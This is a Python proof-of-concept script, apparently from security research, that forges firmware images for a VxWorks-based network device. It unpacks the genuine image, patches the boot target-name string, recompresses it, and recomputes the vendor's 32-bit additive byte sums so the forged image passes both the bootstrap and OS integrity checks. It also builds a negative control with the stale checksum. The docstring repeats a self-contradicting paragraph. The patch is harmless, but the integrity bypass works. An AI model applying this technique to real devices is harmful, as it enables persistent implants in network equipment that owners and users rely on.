#!/usr/bin/env python3
"""B10-27 - forge a patched NOS image that satisfies the vendor's image gate.

usage: python3 -I forge_image.py <package_dir> <out_dir>

<package_dir> holds the genuine zip member `NOS_4.15.1584.A28F-WEB.002.20190227` (see unpack.py).
The forged images re-use the genuine 32-byte header fields (magic, product id, type, version) and
replace only the zlib-compressed VxWorks image by a patched copy.  The patch is a harmless string
edit of the boot banner inside the VxWorks image (attacker-chosen content, same length).

replaces only the zlib-compressed VxWorks image by a patched copy.  The patch is a harmless string
edit of the VxWorks target name ("Target Name: vxTarget" at boot) inside the image (attacker-chosen
content, same length).

The vendor's only integrity value is a 32-bit additive byte sum over the body:
  bootstrap gate (0x8350F468)      : sum of UNSIGNED bytes  == hdr[0x1C]
  NOS extOam gate (0x8049EA10)     : sum of SIGNED bytes    == hdr[0x1C]   (see mipsdis.py)
Written files (<out_dir>/):
  forged_unsigned.img  patched image, hdr[0x1C] = unsigned byte sum (what the bootstrap wants)
  forged_signed.img    patched image, hdr[0x1C] = signed byte sum   (what extOamFileCrcCheck wants)
  forged_nofix.img     patched image with the checksum field of the GENUINE image (negative control)
"""
import hashlib
import struct
import sys
import zlib
from pathlib import Path

NEEDLE = b'vxTarget\x00'
PATCHED = b'b10-27!!\x00'


def s32(x):
    return x - (1 << 32) if x & 0x80000000 else x


def sum_unsigned(b):
    return sum(b) & 0xFFFFFFFF


def sum_signed(b):
    return sum(x - 256 if x >= 0x80 else x for x in b) & 0xFFFFFFFF


def main():
    pkg, out = Path(sys.argv[1]), Path(sys.argv[2])
    src = next(pkg.glob('NOS_*'))
    blob = src.read_bytes()
    hdr = bytearray(blob[:0x20])
    body_len = struct.unpack_from('>I', hdr, 0x14)[0]
    body = blob[0x20:0x20 + body_len]
    tag, stream = body[:1], body[1:]
    dec = zlib.decompressobj()
    payload = dec.decompress(stream, 256 * 1024 * 1024)
    assert dec.eof, 'zlib stream did not end inside the body'
    trailing = len(dec.unused_data)
    magic, f04, prod, f0c, ver, bl, f18, csum = struct.unpack('>IIIIIIII', hdr)
    print(f'genuine member       : {src.name}  {len(blob)} bytes')
    print(f'  header magic       : 0x{magic:08X}  product 0x{prod:08X}  type 0x{f0c:08X}  version 0x{ver:08X}')
    print(f'  body: tag byte     : {tag.hex()} (compression type, checked by bootstrap 0x835A29D0)')
    print(f'  body: zlib stream  : {len(stream)} bytes, trailing padding {trailing} bytes')
    print(f'  payload (VxWorks ELF): {len(payload)} bytes  sha256 {hashlib.sha256(payload).hexdigest()}')
    print(f'  hdr[0x14]/hdr[0x18]: {bl} / {f18}   hdr[0x1C] (checksum) 0x{csum:08X}')
    print(f'  unsigned byte sum  : 0x{sum_unsigned(body):08X}   signed byte sum: 0x{sum_signed(body):08X}')

    hits = payload.count(NEEDLE)
    assert hits >= 1, 'target-name string not found'
    off = payload.find(NEEDLE)
    patched = payload[:off] + PATCHED + payload[off + len(NEEDLE):]
    assert len(patched) == len(payload) and len(PATCHED) == len(NEEDLE)
    ndiff = sum(a != b for a, b in zip(payload, patched))
    print(f'\npatch (attacker content; VxWorks target-name string, ELF offset 0x{off:X}, '
          f'{hits} occurrence(s), first one edited, {ndiff} byte(s) differ):')
    print(f'  - {NEEDLE[:-1].decode()!r}\n  + {PATCHED[:-1].decode()!r}   (printed at boot as "Target Name: <name>")')

    new_stream = zlib.compress(patched, 9)
    new_body = tag + new_stream
    assert zlib.decompress(new_stream) == patched

    def build(checksum):
        h = bytearray(hdr)
        struct.pack_into('>II', h, 0x14, len(new_body), len(new_body))
        struct.pack_into('>I', h, 0x1C, checksum)
        return bytes(h) + new_body

    out.mkdir(parents=True, exist_ok=True)
    files = {
        'forged_unsigned.img': build(sum_unsigned(new_body)),
        'forged_signed.img': build(sum_signed(new_body)),
        'forged_nofix.img': build(csum),           # stale genuine checksum -> must be rejected
    }
    print()
    for name, data in files.items():
        (out / name).write_bytes(data)
        b = data[0x20:]
        stored = struct.unpack_from('>I', data, 0x1C)[0]
        print(f'{name:<20} {len(data):>9} bytes  hdr[0x1C]=0x{stored:08X}  '
              f'unsigned-sum 0x{sum_unsigned(b):08X}  signed-sum 0x{sum_signed(b):08X}  '
              f'sha256 {hashlib.sha256(data).hexdigest()[:16]}...')


if __name__ == '__main__':
    main()
